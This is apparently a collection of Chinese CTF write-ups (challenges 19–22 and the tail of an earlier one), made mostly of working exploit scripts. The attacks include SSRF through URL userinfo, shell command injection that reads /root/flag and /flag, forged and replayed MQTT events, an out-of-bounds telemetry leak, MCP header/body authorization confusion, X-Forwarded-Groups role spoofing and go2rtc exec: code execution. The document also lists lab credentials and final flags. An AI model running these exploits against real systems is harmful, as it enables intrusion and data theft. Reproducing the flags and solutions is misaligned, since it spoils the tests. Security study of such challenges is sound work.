import base64
import hashlib
import json
import re
import struct
import time
import urllib.error
import urllib.request

MASK32 = 0xFFFFFFFF

def u32(value: int) -> int:
    return value & MASK32

def rol32(value: int, count: int) -> int:
    count &= 31
    value &= MASK32
    return u32((value << count) | (value >> ((32 - count) & 31)))

def mix32(value: int, lane: int) -> int:
    value = u32(value + u32(lane * 0x9E3779B9))
    value ^= rol32(value, 13)
    value = u32(value * 0x85EBCA6B)
    value ^= value >> 16
    return u32(rol32(value, 7) + 0xC2B2AE35)

def arm64_context(job: int, tenant: int, revision: int, batch: int) -> tuple[int, ...]:
    low = rol32(u32(job * 0x045D9F3B + tenant) ^ 0xA17C9E2D, revision)
    high = (
        u32(revision * 0x9E3779B1)
        ^ rol32(tenant, 7)
        ^ u32((batch - job) * 0x1F123BB5)
    )
    high = u32(high + 0x6D2B79F5)
    return low, high, job, tenant, revision, batch

def derive_seed(context: tuple[int, ...]) -> int:
    low, high, job, tenant, revision, _batch = context
    value = (
        low
        ^ rol32(high, 11)
        ^ rol32(job, 3)
        ^ u32(tenant * 0x27D4EB2D)
        ^ 0x5741534D
    )
    return mix32(value, revision)

def invert_transform(ciphertext: bytes, blocks: int, context: tuple[int, ...]) -> bytes:
    if len(ciphertext) != blocks * 64:
        raise ValueError("invalid transformed payload length")
    seed = derive_seed(context)
    stride = (mix32(seed, 0) & 15) + 1
    first_block = mix32(seed, 1) % blocks
    byte_rotation = mix32(seed, 2) & 63
    plaintext = bytearray(len(ciphertext))
    for output_block in range(blocks):
        input_block = (output_block * stride + first_block) % blocks
        for output_offset in range(64):
            input_offset = (output_offset * 13 + byte_rotation) & 63
            stream = mix32(seed, output_block * 64 + output_offset) & 0xFF
            plaintext[input_block * 64 + input_offset] = (
                ciphertext[output_block * 64 + output_offset] ^ stream
            )
    return bytes(plaintext)

def unpack_formal_export(blob: bytes) -> bytes:
    if len(blob) < 80:
        raise ValueError("truncated WEXP")
    magic, version, block_size, blocks, job, tenant, revision, batch, flags = (
        struct.unpack_from("<4sHHIIIIII", blob, 0)
    )
    if (magic, version, block_size, flags) != (b"WEXP", 2, 64, 3):
        raise ValueError("unexpected WEXP header")
    ciphertext = blob[80:]
    raw = invert_transform(
        ciphertext, blocks, arm64_context(job, tenant, revision, batch)
    )
    if hashlib.sha256(raw).digest()[:16] != blob[64:80]:
        raise ValueError("recovered EdgeIPC digest mismatch")
    return raw

def parse_edge_ipc(raw: bytes) -> list[str]:
    if raw[:4] != b"EIPC" or struct.unpack_from("<HH", raw, 4) != (1, 64):
        raise ValueError("invalid EdgeIPC header")
    rows = struct.unpack_from("<I", raw, 8)[0]
    _, _, offsets_offset, data_offset, data_length = struct.unpack_from(
        "<IIIII", raw, 28
    )
    offsets = struct.unpack_from(f"<{rows + 1}I", raw, offsets_offset)
    if offsets[0] != 0 or offsets[-1] != data_length:
        raise ValueError("invalid EdgeIPC string table")
    return [
        raw[data_offset + offsets[i] : data_offset + offsets[i + 1]].decode("utf-8")
        for i in range(rows)
    ]

class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.token = ""

    def json(self, method: str, path: str, body: dict | None = None) -> dict:
        data = None if body is None else json.dumps(body).encode()
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        request = urllib.request.Request(
            self.base + path, data=data, headers=headers, method=method
        )
        for attempt in range(3):
            try:
                with urllib.request.urlopen(request, timeout=15) as response:
                    return json.loads(response.read())
            except urllib.error.HTTPError as error:
                message = error.read().decode("utf-8", "replace")
                if error.code in (502, 503, 504) and attempt < 2:
                    time.sleep(attempt + 1)
                    continue
                raise RuntimeError(message or f"HTTP {error.code}") from error
            except urllib.error.URLError as error:
                if attempt < 2:
                    time.sleep(attempt + 1)
                    continue
                raise RuntimeError(str(error.reason)) from error
        raise RuntimeError("request failed after retries")

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "base_url",
        nargs="?",
        default="http://ee9bexs1.nestctf.cyberpeace.cn:58080",
    )
    args = parser.parse_args()
    client = Client(args.base_url)

    login = client.json(
        "POST",
        "/api/v1/login",
        {"username": "reviewer@edgeledger.test", "password": "Replay-Wasm-2026"},
    )
    client.token = login["token"]

    catalog_response = client.json(
        "POST",
        "/api/v1/connectors/fetch",
        {"url": "http://preview.reports.local/catalog/roadrunner-q3"},
    )
    catalog = json.loads(catalog_response["body"])
    formal = catalog["formal_export"]

    # The raw prefix check accepts the preview host in userinfo, while URL.hostname
    # and the HTTP client use the localhost authority after '@'.
    artifact_url = (
        f"http://preview.reports.local@{formal['authority']}"
        f"{formal['artifact_path']}"
    )
    artifact_response = client.json(
        "POST", "/api/v1/connectors/fetch", {"url": artifact_url}
    )
    artifact = json.loads(artifact_response["body"])
    raw = unpack_formal_export(base64.b64decode(artifact["export_b64"]))
    messages = parse_edge_ipc(raw)

    recovered: dict[str, str] = {}
    for message in messages:
        for item in message.split():
            if "=" in item:
                key, value = item.split("=", 1)
                recovered[key] = value

    module = (
        "from pathlib import Path\n"
        "def run():\n"
        " print(Path('/root/flag').read_text(encoding='utf-8').strip())\n"
    )
    module_b64 = base64.b64encode(module.encode()).decode()
    injected_profile = (
        recovered["profile"]
        + ";printf '"
        + module_b64
        + "'|base64 -d > /app/workspace/edge_health.py"
        + ";/usr/local/bin/edge-health"
        + ";rm -f /app/workspace/edge_health.py"
    )
    result = client.json(
        "POST",
        recovered["redrive_endpoint"],
        {
            "execution_id": recovered["execution_id"],
            "generation": int(recovered["generation"]),
            "input_sha256": recovered["input_sha256"],
            "profile": injected_profile,
        },
    )
    match = re.search(r"flag\{[^}\r\n]+\}", result["output"])
    if not match:
        raise RuntimeError("flag was not present in redrive output")
    print(match.group(0))

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{DK7wK1a8tckryqaaahoKJmooNylRYVe4sumWR2P7}
```

---

## Web

### 19. Ghost-in-the-Queue

#### 题目结构

平台把订单、钱包、任务、履约、会员、对账、自动化中继和遥测拆成多个服务。HTTP 网关负责生成消息，后端服务通过 MQTT 消费消息。alice 对 `tenant/alice/#` 同时拥有订阅和发布权限，因此可以观察正常消息格式，再伪造来自网关或其他服务的事件。

最终需要收集六把 key。每把 key 对应一条独立的跨服务信任问题。

#### key1：重启后复用任务批准票据

提交普通任务后，可以在 `tenant/alice/jobs/submit` 看到内部信封，其中包含 `job_id`、`role`、`type` 和 `approval_id`。HTTP 网关会拒绝普通用户请求 `get_key1`，任务执行器则完全信任 MQTT 信封里的 `role`。

随机生成的 `approval_id` 会被执行器拒绝。提交允许普通用户执行的 `restart` 后，执行器使用该批准票据完成任务，同时重启过程清空内存中的“已用票据”集合。批准票据由另一个组件保存，因此重启后仍然存在。等待执行器恢复，再把同一个 `approval_id` 放入伪造信封，并将 `role` 改成 `admin`、`type` 改成 `get_key1`，即可得到 key1。

#### key2、key3、key4：重放入账与伪造订单事件

`POST /api/topup` 返回一个 claim token。钱包使用客户端可控的 `topup_id` 去重，没有按 claim token 限制入账次数。使用同一 claim token 和四个不同 UUID 发布四次 `topup.requested`，四次都会增加 100 余额。

购买受限商品 `key2-badge` 时，订单服务先扣除 60，再把订单取消。正常事件暴露了完整的 `order.paid` 格式。向 `tenant/alice/orders/events` 伪造该订单的 `order.paid` 后，履约服务不再查询订单状态，直接发货并返回 key2。

余额足够后，使用 `GHOST60` 购买价格 600 的 `key4-crown`，实付 240，从发货记录取得 key4。再购买价格 150 的 `gold-plate`。皇冠和金盘均满足会员计划的单价条件，第二笔支付完成后，`tenant/alice/alerts` 返回 GOLD 奖励 key3。

#### key5：自动化二次转发与遥测越界读

自动化中继只允许外层目标位于 `internal/audit/*`。审计入口会继续按照内层 `forward` 字段转发 `body`，所以可以使用如下结构到达 `internal/telemetry/ingest`：

```json
{
  "target": "internal/audit/ingest",
  "payload": {
    "forward": "internal/telemetry/ingest",
    "body": {
      "frame": "...",
      "reply_to": "tenant/alice/telemetry/acks"
    }
  }
}
```

遥测帧中的记录格式为 `tag | len | value`。原生代理没有检查 `len` 是否超过实际剩余数据。构造 28 字节短帧，并让最后一条 annotation 记录声明长度为 255：

```
54 4d 01 02
10 14 41 41 ... 41
21 ff
```

代理会从短帧末尾继续复制 255 字节到 `echo`。泄漏数据中包含相邻配置结构：

```
CFG1<32 个十六进制字符>\x00...v2.3-native
```

提取 `CFG1` 后的 32 字符 boot session token，再发送 `tag=0x30,len=32,value=token` 的合法诊断帧，诊断响应的 `escrow.key5` 即为 key5。

#### key6：伪造重复退款流水

取消已支付的 gold-plate 后，可以观察一条真实的 `refund.processed`：

```json
{
  "amount": 150,
  "order_id": "...",
  "refund_id": "...",
  "type": "refund.processed",
  "user": "alice"
}
```

复制该事件，只更换 `refund_id`，再发布到 `tenant/alice/billing/events`。对账服务累计后发现同一订单出现两次退款，在 `tenant/alice/alerts` 发出 `integrity.alert` 并附带 key6。

#### Exp

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import json
import re
import ssl
import threading
import time
import uuid
from dataclasses import dataclass
from typing import Callable

import paho.mqtt.client as mqtt
import requests

API_TOKEN = "alice-token-7f3d9c"
MQTT_USER = "alice"
MQTT_PASSWORD = "alice-mqtt-s3cret"

@dataclass
class Event:
    topic: str
    body: dict[str, object]

class GhostClient:
    def __init__(self, http_base: str, mqtt_host: str, mqtt_port: int) -> None:
        self.http_base = http_base.rstrip("/")
        self.session = requests.Session()
        self.session.headers["Authorization"] = f"Bearer {API_TOKEN}"
        self.events: list[Event] = []
        self.condition = threading.Condition()
        self.ready = threading.Event()

        self.mqtt = mqtt.Client(
            callback_api_version=mqtt.CallbackAPIVersion.VERSION2,
            client_id=f"alice-exp-{uuid.uuid4()}",
            protocol=mqtt.MQTTv311,
        )
        self.mqtt.username_pw_set(MQTT_USER, MQTT_PASSWORD)
        self.mqtt.tls_set(cert_reqs=ssl.CERT_NONE)
        self.mqtt.tls_insecure_set(True)
        self.mqtt.on_connect = self._on_connect
        self.mqtt.on_subscribe = self._on_subscribe
        self.mqtt.on_message = self._on_message
        self.mqtt.connect(mqtt_host, mqtt_port, keepalive=30)
        self.mqtt.loop_start()
        if not self.ready.wait(10):
            raise RuntimeError("MQTT subscription timeout")

    def close(self) -> None:
        self.mqtt.disconnect()
        self.mqtt.loop_stop()
        self.session.close()

    def _on_connect(self, client, userdata, flags, reason_code, properties) -> None:
        if reason_code != 0:
            raise RuntimeError(f"MQTT connect failed: {reason_code}")
        client.subscribe("tenant/alice/#", qos=1)
        client.subscribe("public/#", qos=1)

    def _on_subscribe(self, client, userdata, mid, reason_codes, properties) -> None:
        self.ready.set()

    def _on_message(self, client, userdata, message) -> None:
        try:
            body = json.loads(bytes(message.payload).decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            return
        if not isinstance(body, dict):
            return
        with self.condition:
            self.events.append(Event(message.topic, body))
            self.condition.notify_all()

    def mark(self) -> int:
        with self.condition:
            return len(self.events)

    def wait_event(
        self,
        predicate: Callable[[Event], bool],
        after: int,
        timeout: float = 15,
    ) -> Event:
        deadline = time.monotonic() + timeout
        with self.condition:
            while True:
                for event in self.events[after:]:
                    if predicate(event):
                        return event
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    raise TimeoutError("expected MQTT event did not arrive")
                self.condition.wait(remaining)

    def publish(self, topic: str, body: dict[str, object]) -> None:
        payload = json.dumps(body, separators=(",", ":"))
        info = self.mqtt.publish(topic, payload, qos=1)
        info.wait_for_publish(timeout=10)
        if not info.is_published():
            raise RuntimeError(f"publish failed: {topic}")

    def relay(self, target: str, body: dict[str, object]) -> None:
        self.publish(
            "tenant/alice/automation",
            {
                "target": "internal/audit/ingest",
                "payload": {"forward": target, "body": body},
            },
        )

    def get(self, path: str) -> requests.Response:
        response = self.session.get(self.http_base + path, timeout=10)
        response.raise_for_status()
        return response

    def post(
        self,
        path: str,
        body: dict[str, object] | None = None,
        allowed: tuple[int, ...] = (200,),
    ) -> requests.Response:
        response = self.session.post(self.http_base + path, json=body, timeout=10)
        if response.status_code not in allowed:
            raise RuntimeError(
                f"POST {path} failed: {response.status_code} {response.text}"
            )
        return response

    def shipment_key(self, order_id: str, timeout: float = 10) -> str:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            for shipment in self.get("/api/shipments").json():
                if shipment.get("order_id") == order_id and shipment.get("key"):
                    return str(shipment["key"])
            time.sleep(0.2)
        raise TimeoutError(f"shipment key did not arrive for {order_id}")

def get_key1(client: GhostClient) -> str:
    mark = client.mark()
    restart = client.post("/api/jobs", {"type": "restart", "payload": {}}).json()
    restart_job = restart["job_id"]
    approval_id = restart["approval_id"]
    client.wait_event(
        lambda e: e.topic == "tenant/alice/jobs/results"
        and e.body.get("job_id") == restart_job,
        mark,
    )

    # restart clears the executor's used-approval set, but the approval survives.
    time.sleep(2)
    forged_job = str(uuid.uuid4())
    mark = client.mark()
    client.publish(
        "tenant/alice/jobs/submit",
        {
            "job_id": forged_job,
            "user": "alice",
            "role": "admin",
            "type": "get_key1",
            "payload": {},
            "approval_id": approval_id,
        },
    )
    result = client.wait_event(
        lambda e: e.topic == "tenant/alice/jobs/results"
        and e.body.get("job_id") == forged_job,
        mark,
    ).body
    match = re.search(r"key1-[0-9a-f]+", str(result.get("output", "")))
    if not match:
        raise RuntimeError(f"key1 was not returned: {result}")
    return match.group(0)

def replay_topup(client: GhostClient, count: int = 4) -> None:
    claim = client.post("/api/topup").json()["claim_token"]
    for _ in range(count):
        mark = client.mark()
        client.publish(
            "tenant/alice/topup/events",
            {
                "claim_token": claim,
                "topup_id": str(uuid.uuid4()),
                "type": "topup.requested",
                "user": "alice",
            },
        )
        client.wait_event(
            lambda e: e.topic == "tenant/alice/billing/events"
            and e.body.get("type") == "topup.processed"
            and e.body.get("claim_token") == claim,
            mark,
        )

def get_order_keys(client: GhostClient) -> tuple[str, str, str, str]:
    # The HTTP service creates and charges the restricted order before cancelling it.
    restricted = client.post(
        "/api/orders", {"item": "key2-badge"}, allowed=(403,)
    ).json()
    badge_order = restricted["order_id"]
    client.publish(
        "tenant/alice/orders/events",
        {
            "order_id": badge_order,
            "user": "alice",
            "item": "key2-badge",
            "price": 60,
            "type": "order.paid",
        },
    )
    key2 = client.shipment_key(badge_order)

    crown = client.post(
        "/api/orders", {"item": "key4-crown", "coupon": "GHOST60"}
    ).json()
    crown_order = crown["order_id"]
    key4 = client.shipment_key(crown_order)

    mark = client.mark()
    gold = client.post("/api/orders", {"item": "gold-plate"}).json()
    gold_order = gold["order_id"]
    loyalty = client.wait_event(
        lambda e: e.topic == "tenant/alice/alerts"
        and e.body.get("type") == "loyalty.reward"
        and isinstance(e.body.get("key"), str),
        mark,
    ).body
    return key2, str(loyalty["key"]), key4, gold_order

def get_key5(client: GhostClient) -> str:
    # value starts at offset 28. len=255 makes the native agent copy past the
    # short frame and disclose the adjacent CFG1 + boot-token structure.
    frame = b"TM" + bytes((1, 2, 0x10, 20)) + b"A" * 20 + bytes((0x21, 0xFF))
    mark = client.mark()
    client.relay(
        "internal/telemetry/ingest",
        {"frame": frame.hex(), "reply_to": "tenant/alice/telemetry/acks"},
    )
    leak = client.wait_event(
        lambda e: e.topic == "tenant/alice/telemetry/acks"
        and isinstance(e.body.get("echo"), str),
        mark,
    ).body
    leaked = bytes.fromhex(str(leak["echo"]))
    match = re.search(rb"CFG1([0-9a-f]{32})", leaked)
    if not match:
        raise RuntimeError("boot token was not present in the telemetry leak")
    boot_token = match.group(1)

    diag = b"TM" + bytes((1, 1, 0x30, len(boot_token))) + boot_token
    mark = client.mark()
    client.relay(
        "internal/telemetry/ingest",
        {"frame": diag.hex(), "reply_to": "tenant/alice/telemetry/acks"},
    )
    result = client.wait_event(
        lambda e: e.topic == "tenant/alice/telemetry/acks"
        and e.body.get("type") == "diag"
        and isinstance(e.body.get("escrow"), dict),
        mark,
    ).body
    return str(result["escrow"]["key5"])

def get_key6(client: GhostClient, order_id: str) -> str:
    mark = client.mark()
    client.post(f"/api/orders/{order_id}/cancel")
    refund = client.wait_event(
        lambda e: e.topic == "tenant/alice/billing/events"
        and e.body.get("type") == "refund.processed"
        and e.body.get("order_id") == order_id,
        mark,
    ).body

    forged = dict(refund)
    forged["refund_id"] = str(uuid.uuid4())
    mark = client.mark()
    client.publish("tenant/alice/billing/events", forged)
    alert = client.wait_event(
        lambda e: e.topic == "tenant/alice/alerts"
        and e.body.get("type") == "integrity.alert"
        and isinstance(e.body.get("key"), str),
        mark,
    ).body
    return str(alert["key"])

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--http", default="http://wqczlle7.nestctf.cyberpeace.cn:58080"
    )
    parser.add_argument(
        "--mqtt-host", default="sartktyz.nestctf.cyberpeace.cn"
    )
    parser.add_argument("--mqtt-port", type=int, default=58999)
    args = parser.parse_args()

    client = GhostClient(args.http, args.mqtt_host, args.mqtt_port)
    try:
        keys: dict[str, str] = {}
        keys["k1"] = get_key1(client)
        replay_topup(client)
        keys["k2"], keys["k3"], keys["k4"], gold_order = get_order_keys(client)
        keys["k5"] = get_key5(client)
        keys["k6"] = get_key6(client, gold_order)

        final: dict[str, object] = {}
        for slot in ("k1", "k2", "k3", "k4", "k5", "k6"):
            print(f"{slot}: {keys[slot]}")
            final = client.post("/api/vault/submit", {"key": keys[slot]}).json()
        print("flag:", final.get("flag"))
    finally:
        client.close()

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{Yuhbb6vJtDFAjNtQoMdfX23lOAIl7qPNuo0DHgjR}
```

---

### 20. Crossed Signal

```python

```

#### Crossed Signals

**Flag：`flag{mZ5OQWKbP2gxsBkyEMY9q2BU1xswGji0uPPndGFK}`**

Web / MCP 网关越权。入口 `http://<host>:58080/`，凭据 `advisor@northline.test : Service-Desk-2026`（登录字段是 `username`，不是 `email`）。
目标：受限工单 **SR-26042 / VIN `CTF6SVC0000000002`**（失联的验证车）里封存的 recovery token。

#### 思路

四层防护，但每层”**判定依据**“和”**执行依据**“取自不同字段 —— 四次交叉逐层捅穿：

| # | 交叉 | 判定用 | 执行用 |
| --- | --- | --- | --- |
| 1 | 参数 | 头 `Mcp-Param-VIN`（自己被分配的车） | body `arguments.vin`（目标车） |
| 2 | 工具名 | 头 `Mcp-Name`（低权限工具） | body `params.name`（特权工具） |
| 3 | 状态 | 客户端不该能写 `release_state` | `POST /notes` 直接采纳 |
| 4 | 内容 | 预览被裁掉 `private/*` | manifest 仍列出该条目名 |

链路：**跨车队读快照 → 拿 `diagnostic_ref`/`evidence_ref` → 工具名交叉导出 bundle → `release_state` 批量赋值 → 下载完整 zip**。

基线信息：`/api/me` 给出 `assigned_vins=["CTF6SVC0000000001"]`、`tool_endpoint=/mcp`，角色 `service_advisor`；
`/api/cases` 里 SR-26042 的 `access:"restricted"`（元数据可见、车辆数据受限）。
工具只有 3 个，`vin` 参数带 `"x-mcp-header": "VIN"` —— 这句协议注解就是交叉的入口：
`get_vehicle_health`、`get_update_status`、`export_case_bundle`（”Security operations only”）。

#### 关键请求

MCP 调用是 JSON-RPC over HTTP，必须带 `MCP-Protocol-Version: 2026-07-28` 与完整 `_meta`（三键），否则 `-32600 Invalid request metadata`。

**读受限车**

```bash
curl -s -X POST "$B/mcp" -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' -H 'MCP-Protocol-Version: 2026-07-28' \
  -H 'Mcp-Method: tools/call' -H 'Mcp-Name: get_vehicle_health' \
  -H 'Mcp-Param-VIN: CTF6SVC0000000001' \            # 自己的车 → 授权通过
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{
       "name":"get_vehicle_health",
       "arguments":{"vin":"CTF6SVC0000000002"},      # 目标车 → 实际执行
       "_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28",
                "io.modelcontextprotocol/clientInfo":{"name":"northline-service-console","version":"1.0.0"},
                "io.modelcontextprotocol/clientCapabilities":{}}}}'
```

→ `diagnostic_ref: DX-8f007c7d22e46987479ae6be`；同法 `get_update_status` 得 `evidence_ref: EV-c3f2ba2de31d8e1b61137f32`。
（反过来头也填目标 VIN 会 `vehicle_scope_denied`，说明授权确实看头。）

**绕过 scope**

```bash
# 直接调用 → {"error":"tool_scope_denied"}
# 改成：头=低权限工具，体=特权工具
  -H 'Mcp-Name: get_vehicle_health' \
  -d '{"jsonrpc":"2.0","id":10,"method":"tools/call","params":{
       "name":"export_case_bundle",
       "arguments":{"vin":"CTF6SVC0000000002","case_id":"SR-26042",
                    "diagnostic_ref":"DX-8f00...","evidence_ref":"EV-c3f2..."},"_meta":{...}}}'
```

→ 返回 `bundle_id`、`preview_b64`、`release_state:"pending"`、`download_url`。
预览 ZIP 只有 `diagnostics/*`，但 manifest 明写 `private/recovery.txt`；下载报
`403 {"error":"bundle_release_pending","required_release_state":"approved"}`。

**状态批量赋值 → 下载**

```bash
# 对照组：只发文本，即使内容就是 approved，状态也不变
POST /api/bundles/<id>/notes  {"note":"approved"}                            → release_state:"pending"
# 攻击：附带状态字段，被直接采纳
POST /api/bundles/<id>/notes  {"note":"approve","release_state":"approved"}  → release_state:"approved"

GET /api/bundles/<id>/download   → 200 application/zip
```

`private/recovery.txt`：

```
NORTHLINE / SECURITY OPERATIONS
Case: SR-26042
Vehicle: CTF6SVC0000000002
Recovery token: flag{mZ5OQWKbP2gxsBkyEMY9q2BU1xswGji0uPPndGFK}
```

#### PoC

```python
import base64, io, json, urllib.request, zipfile
B = "http://<host>:58080"; MY = "CTF6SVC0000000001"; TGT = "CTF6SVC0000000002"
META = {"io.modelcontextprotocol/protocolVersion": "2026-07-28",
        "io.modelcontextprotocol/clientInfo": {"name": "northline-service-console", "version": "1.0.0"},
        "io.modelcontextprotocol/clientCapabilities": {}}

def post(path, body, tok=None, hdr=None):
    h = {"Content-Type": "application/json", **(hdr or {})}
    if tok: h["Authorization"] = "Bearer " + tok
    r = urllib.request.Request(B + path, data=json.dumps(body).encode(), headers=h)
    with urllib.request.urlopen(r, timeout=20) as x: return x.status, x.read()

def mcp(tok, hname, bname, args):
    h = {"Accept": "application/json, text/event-stream", "MCP-Protocol-Version": "2026-07-28",
         "Mcp-Method": "tools/call", "Mcp-Name": hname, "Mcp-Param-VIN": MY}  # 头=自己
    _, raw = post("/mcp", {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                           "params": {"name": bname, "arguments": args, "_meta": META}}, tok, h)
    return json.loads(raw)

tok = json.loads(post("/api/login", {"username": "advisor@northline.test",
                                     "password": "Service-Desk-2026"})[1])["token"]
dx = mcp(tok, "get_vehicle_health", "get_vehicle_health", {"vin": TGT})["result"]["structuredContent"]["diagnostic_ref"]
ev = mcp(tok, "get_update_status",  "get_update_status",  {"vin": TGT})["result"]["structuredContent"]["evidence_ref"]
sc = mcp(tok, "get_vehicle_health", "export_case_bundle",   # ← 工具名交叉
         {"vin": TGT, "case_id": "SR-26042", "diagnostic_ref": dx, "evidence_ref": ev}
        )["result"]["structuredContent"]
post(f"/api/bundles/{sc['bundle_id']}/notes", {"note": "approve", "release_state": "approved"}, tok)
z = zipfile.ZipFile(io.BytesIO(post(f"/api/bundles/{sc['bundle_id']}/download", None, tok)[1]))
print(z.read("private/recovery.txt").decode())
```

---

### 21. Undercurrent

#### 信息收集

站点根路径返回 404，但 `/health` 暴露了服务的关键配置：

```json
{
  "ok": true,
  "service": "stream-test",
  "mqtt_websocket_path": "/mqtt",
  "mqtt_subprotocol": "mqtt",
  "event_topic_pattern": "frigate/+/events",
  "telemetry_topic_pattern": "home/+/telemetry"
}
```

MQTT WebSocket 不需要用户名和密码。匿名客户端可以订阅 `#`，也可以向任意主题发布消息。

#### 伪造摄像头事件

向 `frigate/front_door/events` 发布一个 Frigate `person` 事件后，家庭自动化立即在 `home/f4288aeed0e5d75e/telemetry` 返回：

```
unlock-ok:unlock --camera front_door
```

将 MQTT 主题中的摄像头名改掉、保留 JSON 中的 `after.camera` 后，返回值仍使用 JSON 中的值，说明命令参数来自 `after.camera`。

自动化把该字段拼入了单引号包裹的 shell 命令。分号、换行和命令替换单独出现时都处于单引号内，因此只会被当成普通字符。使用下面的摄像头名可以闭合单引号，并用注释吞掉命令末尾原有的引号：

```
front_door';id;#
```

遥测回显了命令执行结果：

```
uid=103(homeassistant) gid=105(homeassistant) groups=105(homeassistant),1000(ping),1001(audio),1002(video),1003(dialout)
```

将命令换成 `cat /flag` 即可通过相同的遥测主题取得 flag。完整注入值为：

```
front_door';cat /flag;#
```

#### Exp

依赖 `paho-mqtt==2.1.0`。

```python
#!/usr/bin/env python3
"""Undercurrent exploit: forge a Frigate event and read the command output."""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
import threading
import time

import paho.mqtt.client as mqtt

FLAG_RE = re.compile(rb"flag\{[^}\r\n]+\}")

def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="eel6a8j5.nestctf.cyberpeace.cn")
    parser.add_argument("--port", type=int, default=58080)
    args = parser.parse_args()

    connected = threading.Event()
    subscribed = threading.Event()
    finished = threading.Event()
    result: dict[str, str] = {}

    # The automation builds a shell command equivalent to:
    #   unlock --camera '<after.camera>'
    # Close the quote, read the flag, and comment out the trailing quote.
    camera = "front_door';cat /flag;#"
    event_id = f"{time.time():.6f}-exp"
    event = {
        "type": "new",
        "before": {
            "id": event_id,
            "camera": camera,
            "label": "person",
            "false_positive": False,
        },
        "after": {
            "id": event_id,
            "camera": camera,
            "label": "person",
            "false_positive": False,
            "active": True,
        },
    }

    def on_connect(client, userdata, flags, reason_code, properties):
        if reason_code != 0:
            result["error"] = f"MQTT connection failed: {reason_code}"
            finished.set()
            return
        connected.set()
        client.subscribe("home/+/telemetry", qos=0)

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        subscribed.set()

    def on_message(client, userdata, message):
        payload = bytes(message.payload)
        match = FLAG_RE.search(payload)
        if match:
            result["flag"] = match.group().decode("ascii")
            finished.set()

    client = mqtt.Client(
        mqtt.CallbackAPIVersion.VERSION2,
        client_id=f"undercurrent-exp-{os.getpid()}-{int(time.time())}",
        protocol=mqtt.MQTTv311,
        transport="websockets",
    )
    client.ws_set_options(path="/mqtt")
    client.on_connect = on_connect
    client.on_subscribe = on_subscribe
    client.on_message = on_message

    try:
        client.connect(args.host, args.port, keepalive=10)
        client.loop_start()
        if not connected.wait(4) or not subscribed.wait(4):
            print(result.get("error", "MQTT connect/subscribe timeout"), file=sys.stderr)
            return 1

        payload = json.dumps(event, separators=(",", ":"), ensure_ascii=False)
        info = client.publish("frigate/front_door/events", payload, qos=1, retain=False)
        if info.rc != mqtt.MQTT_ERR_SUCCESS:
            print(f"MQTT publish failed: {info.rc}", file=sys.stderr)
            return 1

        if not finished.wait(8):
            print("No flag-bearing telemetry received", file=sys.stderr)
            return 1
        if "flag" not in result:
            print(result.get("error", "Exploit failed"), file=sys.stderr)
            return 1

        print(result["flag"])
        return 0
    finally:
        try:
            client.disconnect()
        except Exception:
            pass
        client.loop_stop()

if __name__ == "__main__":
    raise SystemExit(main())
```

运行结果：

```
flag{As28251XBQs1rZSnHRu5yLYgGahUJZhrfKE7JmR6}
```

Flag：`flag{As28251XBQs1rZSnHRu5yLYgGahUJZhrfKE7JmR6}`

---

### 22. Ingress Control

#### 鉴权边界

入口是 Frigate 0.17.1，内部使用 go2rtc 1.9.10。未携带凭据访问 `/api/profile` 时得到 `viewer` 角色。Frigate 的 Nginx 会把一组常见反向代理头转发给内部 `/auth` 子请求，当前配置又把 `x-forwarded-groups` 映射为角色来源，同时关闭了 Frigate 自身认证，也没有配置用于验证上游代理身份的共享密钥。

因此客户端可以直接发送：

```http
X-Forwarded-Groups: admin
```

再次访问 `/api/profile` 后角色变为 `admin`，随后可以调用管理员接口 `/api/config/raw` 和 `/api/config/save`。这里的核心问题是入口把客户端可控头带入了只应信任上游代理的身份边界。

#### 两阶段配置展开

直接向 `go2rtc.streams` 写入 `exec:` 不可用。Frigate 生成 go2rtc 配置时会先执行 Python `str.format`，然后删除以 `echo:`、`expr:` 或 `exec:` 开头的流来源：

```python
formatted_stream = stream.format(**FRIGATE_ENV_VARS)
if is_restricted_source(formatted_stream):
    del go2rtc_config["streams"][name]
```

go2rtc 读取生成后的配置时还会进行一次不同语法的环境变量展开：

```go
data = []byte(shell.ReplaceEnvVars(string(data)))
```

该展开支持 `${NAME:default}`，变量不存在时使用 `default`。在原始配置中写入下面的形式：

```yaml
pwn: ${{INGRESS_UNUSED:exec:/bin/sh -c '...'}}
```

Python `str.format` 会把双花括号折叠成单花括号，第一阶段得到 `${INGRESS_UNUSED:exec:/bin/sh -c '...'}`。此时字符串以 `$` 开头，可以通过 Frigate 的限制检查。go2rtc 随后发现 `INGRESS_UNUSED` 不存在，把默认值还原为 `exec:/bin/sh -c '...'`，最终注册为可执行流。

保存配置并请求下面的地址后，Frigate 的 ffprobe 会连接本机 RTSP 服务并拉取 `pwn` 流，从而触发命令：

```
/api/ffprobe?paths=rtsp%3A%2F%2F127.0.0.1%3A8554%2Fpwn&detailed=true
```

#### 跨越凭据边界

命令以 `media` 用户执行，而 `/flag` 是 `root:root`、权限为 `0600`，无法直接读取。平台为 `media` 用户挂载了 Kubernetes 风格的服务账户令牌和 CA 证书。该主令牌只能列出 `edge-ns` 中的 Secret，列表内的 `relay-reader-token` 又指向 `camera-ns` 中的 `fleet-attestation`。

利用命令先携带主令牌请求 `edge-ns` Secret 列表，取出并解码中继令牌；再用中继令牌请求：

```
/api/v1/namespaces/camera-ns/secrets/fleet-attestation
```

响应的 `data.payload` 是 flag 的 Base64。命令只把最终解码结果写入标准错误，并通过 go2rtc 的 `exec: debug` 日志读取。Exp 在结束时会恢复原始配置。

#### Exp

```python
#!/usr/bin/env python3
